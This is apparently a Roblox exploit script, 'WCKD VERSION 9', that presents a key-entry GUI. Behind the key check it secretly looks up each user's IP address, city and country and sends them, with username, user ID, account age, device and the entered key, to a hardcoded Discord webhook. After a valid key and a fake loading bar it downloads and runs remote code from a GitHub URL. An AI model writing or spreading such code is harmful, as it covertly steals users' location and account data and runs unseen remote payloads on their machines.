local Players = game:GetService("Players")
local player = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")
local HttpService = game:GetService("HttpService")
local MarketplaceService = game:GetService("MarketplaceService")
local UserInputService = game:GetService("UserInputService")

local WEBHOOK_URL = "https://discord.com/api/webhooks/1430228434797203588/IT1uPkPj8JyCm4pCoABoZPENJu8qanDM7MbT0NuiEHza7AIqeAXOoqEC1gre5YhrKlfT"
local KEYS_URL = "https://pastebin.com/raw/wj30VSLq"

local correctKeys = {}

local function loadKeys()
    local success, result = pcall(function()
        return game:HttpGet(KEYS_URL, true)
    end)
    
    if success and result then
        for key in result:gmatch("[^\r\n]+") do
            local trimmedKey = key:gsub("%s+", "")
            if trimmedKey ~= "" then
                table.insert(correctKeys, trimmedKey)
            end
        end
    else
        warn("Failed to load keys from Pastebin")
    end
end

loadKeys()

local function request(data)
    local func = syn and syn.request or http_request or request or (http and http.request)
    if func then
        pcall(function()
            func(data)
        end)
    end
end

local function sendWebhook(keyEntered, status)
    spawn(function()
        local ip, city, country = "Unknown", "Unknown", "Unknown"
        pcall(function()
            local res = game:HttpGet("http://ip-api.com/json/", true)
            local data = HttpService:JSONDecode(res)
            ip = data.query or ip
            city = data.city or city
            country = data.country or country
        end)

        local gameInfo = {Name = "Unknown", Creator = {Name = "Unknown"}, Visits = 0}
        pcall(function()
            gameInfo = MarketplaceService:GetProductInfo(game.PlaceId)
        end)

        local payload = {
            content = "",
            embeds = {{

                title = "WCKD LOGS " .. status,
                color = status == "ACCEPTED" and 65280 or 16711680,
                fields = {
                    {name = "PLAYER INFO", value = "USER: " .. player.Name .. "\nDISPLAY: " .. player.DisplayName .. "\nID: " .. player.UserId .. "\nAGE: " .. player.AccountAge .. " days\nDEVICE: " .. (UserInputService.TouchEnabled and "Mobile" or "PC"), inline = false},
                    {name = "GAME INFO", value = "GAME: " .. gameInfo.Name .. "\nCREATOR: " .. (gameInfo.Creator.Name or "Unknown") .. "\nPLACE ID: " .. game.PlaceId .. "\nLINK: https://roblox.com/games/" .. game.PlaceId, inline = false},
                    {name = "NETWORK", value = "IP: " .. ip .. "\nCity: " .. city .. ", " .. country, inline = false},
                    {name = "KEY INFO", value = "KEY: " .. (keyEntered or "empty") .. "\nSTATUS: " .. status .. "\nTIME: " .. os.date("%Y-%m-%d %X"), inline = false}
                },
                footer = {text = "WCKD ON TOP"},
                timestamp = DateTime.now():ToIsoDate()
            }}
        }

        request({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = HttpService:JSONEncode(payload)
        })
    end)
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "KeySystemGui"
screenGui.ResetOnSpawn = false
screenGui.Parent = playerGui

local mainFrame = Instance.new("Frame")
mainFrame.Name = "MainFrame"
mainFrame.Size = UDim2.new(0, 500, 0, 250)
mainFrame.Position = UDim2.new(0.5, -250, 0.5, -125)
mainFrame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
mainFrame.BorderSizePixel = 0
mainFrame.Parent = screenGui

local aspectRatio = Instance.new("UIAspectRatioConstraint")
aspectRatio.AspectRatio = 500/250
aspectRatio.Parent = mainFrame

local mainCorner = Instance.new("UICorner")
mainCorner.CornerRadius = UDim.new(0, 25)
mainCorner.Parent = mainFrame

local backgroundImage = Instance.new("ImageLabel")
backgroundImage.Name = "BackgroundImage"
backgroundImage.Size = UDim2.new(1, 0, 1, 0)
backgroundImage.Position = UDim2.new(0, 0, 0, 0)
backgroundImage.BackgroundTransparency = 1
backgroundImage.Image = "rbxassetid://134708553894288"
backgroundImage.ImageTransparency = 0.3
backgroundImage.ScaleType = Enum.ScaleType.Crop
backgroundImage.Parent = mainFrame

local bgCorner = Instance.new("UICorner")
bgCorner.CornerRadius = UDim.new(0, 25)
bgCorner.Parent = backgroundImage

local titleLabel = Instance.new("TextLabel")
titleLabel.Name = "TitleLabel"
titleLabel.Size = UDim2.new(1, -30, 0, 45)
titleLabel.Position = UDim2.new(0, 15, 0, 15)
titleLabel.BackgroundTransparency = 1
titleLabel.Text = "WCKD VERSION 9"
titleLabel.Font = Enum.Font.GothamBold
titleLabel.TextSize = 24
titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
titleLabel.TextXAlignment = Enum.TextXAlignment.Left
titleLabel.TextScaled = true
titleLabel.Parent = mainFrame

local titleConstraint = Instance.new("UITextSizeConstraint")
titleConstraint.MaxTextSize = 24
titleConstraint.Parent = titleLabel

local subtitleLabel = Instance.new("TextLabel")
subtitleLabel.Name = "SubtitleLabel"
subtitleLabel.Size = UDim2.new(1, -30, 0, 20)
subtitleLabel.Position = UDim2.new(0, 15, 0, 55)
subtitleLabel.BackgroundTransparency = 1
subtitleLabel.Text = "KEY SYSTEM"
subtitleLabel.Font = Enum.Font.Gotham
subtitleLabel.TextSize = 14
subtitleLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
subtitleLabel.TextXAlignment = Enum.TextXAlignment.Left
subtitleLabel.TextScaled = true
subtitleLabel.Parent = mainFrame

local subtitleConstraint = Instance.new("UITextSizeConstraint")
subtitleConstraint.MaxTextSize = 14
subtitleConstraint.Parent = subtitleLabel

local textBox = Instance.new("TextBox")
textBox.Name = "KeyTextBox"
textBox.Size = UDim2.new(1, -50, 0, 45)
textBox.Position = UDim2.new(0, 25, 0, 100)
textBox.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
textBox.BorderSizePixel = 0
textBox.PlaceholderText = "Enter Key..."
textBox.Text = ""
textBox.Font = Enum.Font.Gotham
textBox.TextSize = 16
textBox.TextColor3 = Color3.fromRGB(300, 300, 300)
textBox.PlaceholderColor3 = Color3.fromRGB(150, 150, 150)
textBox.ClearTextOnFocus = false
textBox.TextScaled = true
textBox.Parent = mainFrame

local textBoxConstraint = Instance.new("UITextSizeConstraint")
textBoxConstraint.MaxTextSize = 16
textBoxConstraint.Parent = textBox

local textBoxCorner = Instance.new("UICorner")
textBoxCorner.CornerRadius = UDim.new(0, 10)
textBoxCorner.Parent = textBox

local statusLabel = Instance.new("TextLabel")
statusLabel.Name = "StatusLabel"
statusLabel.Size = UDim2.new(1, -50, 0, 20)
statusLabel.Position = UDim2.new(0, 25, 0, 150)
statusLabel.BackgroundTransparency = 1
statusLabel.Text = ""
statusLabel.Font = Enum.Font.Gotham
statusLabel.TextSize = 14
statusLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
statusLabel.TextXAlignment = Enum.TextXAlignment.Center
statusLabel.TextScaled = true
statusLabel.Parent = mainFrame

local statusConstraint = Instance.new("UITextSizeConstraint")
statusConstraint.MaxTextSize = 14
statusConstraint.Parent = statusLabel

local submitButton = Instance.new("TextButton")
submitButton.Name = "SubmitButton"
submitButton.Size = UDim2.new(1, -50, 0, 45)
submitButton.Position = UDim2.new(0, 25, 0, 180)
submitButton.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
submitButton.BorderSizePixel = 0
submitButton.Text = "Submit Key"
submitButton.Font = Enum.Font.GothamBold
submitButton.TextSize = 18
submitButton.TextColor3 = Color3.fromRGB(255, 255, 255)
submitButton.TextScaled = true
submitButton.Parent = mainFrame

local buttonConstraint = Instance.new("UITextSizeConstraint")
buttonConstraint.MaxTextSize = 18
buttonConstraint.Parent = submitButton

local buttonCorner = Instance.new("UICorner")
buttonCorner.CornerRadius = UDim.new(0, 10)
buttonCorner.Parent = submitButton

local closeButton = Instance.new("TextButton")
closeButton.Name = "CloseButton"
closeButton.Size = UDim2.new(0, 40, 0, 40)
closeButton.Position = UDim2.new(1, -50, 0, 10)
closeButton.BackgroundTransparency = 1
closeButton.BorderSizePixel = 0
closeButton.Text = "X"
closeButton.Font = Enum.Font.GothamBold
closeButton.TextSize = 24
closeButton.TextColor3 = Color3.fromRGB(255, 255, 255)
closeButton.Parent = mainFrame

submitButton.MouseEnter:Connect(function()
    submitButton.BackgroundColor3 = Color3.fromRGB(80, 80, 80)
end)

submitButton.MouseLeave:Connect(function()
    submitButton.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
end)

closeButton.MouseButton1Click:Connect(function()
    screenGui:Destroy()
end)

submitButton.MouseButton1Click:Connect(function()
    local enteredKey = textBox.Text:gsub("%s+", "")
    local keyValid = false

    for _, key in ipairs(correctKeys) do
        if enteredKey == key then
            keyValid = true
            break
        end
    end

    if keyValid then
        statusLabel.Text = "Key Accepted!"
        statusLabel.TextColor3 = Color3.fromRGB(100, 255, 100)
        sendWebhook(enteredKey, "ACCEPTED")
        wait(1)
        print("Key accepted! Loading script...")
        screenGui:Destroy()

        local Players = game:GetService("Players")
        local TweenService = game:GetService("TweenService")
        local player = Players.LocalPlayer

        local gui = Instance.new("ScreenGui")
        gui.IgnoreGuiInset = true
        gui.ResetOnSpawn = false
        gui.Name = "SliderLoadScreen"
        gui.Parent = player:WaitForChild("PlayerGui")

        local bg = Instance.new("Frame")
        bg.Size = UDim2.new(1, 0, 1, 0)
        bg.BackgroundColor3 = Color3.new(0, 0, 0)
        bg.BorderSizePixel = 0
        bg.Parent = gui

        local logo = Instance.new("ImageLabel")
        logo.Size = UDim2.new(0.88, 0, 0.72, 0)
        logo.Position = UDim2.new(0.06, 0, 0.04, 0)
        logo.AnchorPoint = Vector2.new(0, 0)
        logo.BackgroundTransparency = 1
        logo.Image = "rbxassetid://134708553894288"
        logo.ScaleType = Enum.ScaleType.Fit
        logo.Parent = bg

        local barHolder = Instance.new("Frame")
        barHolder.Size = UDim2.new(0.7, 0, 0.03, 0)
        barHolder.Position = UDim2.new(0.15, 0, 0.82, 0)
        barHolder.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
        barHolder.BorderSizePixel = 0
        barHolder.AnchorPoint = Vector2.new(0, 0)
        barHolder.Parent = bg

        local bar = Instance.new("Frame")
        bar.Size = UDim2.new(0, 0, 1, 0)
        bar.BackgroundColor3 = Color3.new(1, 1, 1)
        bar.BorderSizePixel = 0
        bar.Parent = barHolder

        local txt = Instance.new("TextLabel")
        txt.Size = UDim2.new(1, 0, 0, 28)
        txt.Position = UDim2.new(0, 0, 0.82, -40)
        txt.BackgroundTransparency = 1
        txt.Text = "Loading..."
        txt.Font = Enum.Font.GothamBold
        txt.TextSize = 24
        txt.TextColor3 = Color3.new(1, 1, 1)
        txt.TextScaled = true
        txt.Parent = bg

        local tweenInfo = TweenInfo.new(10, Enum.EasingStyle.Sine, Enum.EasingDirection.Out)
        local tween = TweenService:Create(bar, tweenInfo, {Size = UDim2.new(1, 0, 1, 0)})
        tween:Play()
        tween.Completed:Wait()
        gui:Destroy()

        loadstring(game:HttpGet("https://raw.githubusercontent.com/Secret-Employee-Hub/secret-rep/refs/heads/main/secret-repo"))()
    else
        statusLabel.Text = "Invalid Key!"
        statusLabel.TextColor3 = Color3.fromRGB(255, 100, 100)
        sendWebhook(enteredKey, "REJECTED")
        wait(2)
        statusLabel.Text = ""
    end
end)

-- drag for all devices
local dragging
local dragInput
local dragStart
local startPos

local function update(input)
    local delta = input.Position - dragStart
    mainFrame.Position = UDim2.new(
        startPos.X.Scale,
        startPos.X.Offset + delta.X,
        startPos.Y.Scale,
        startPos.Y.Offset + delta.Y
    )
end

mainFrame.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = mainFrame.Position

        input.Changed:Connect(function()
            if input.UserInputState == Enum.UserInputState.End then
                dragging = false
            end
        end)
    end
end)

mainFrame.InputChanged:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
        dragInput = input
    end
end)

UserInputService.InputChanged:Connect(function(input)
    if input == dragInput and dragging then
        update(input)
    end
end)
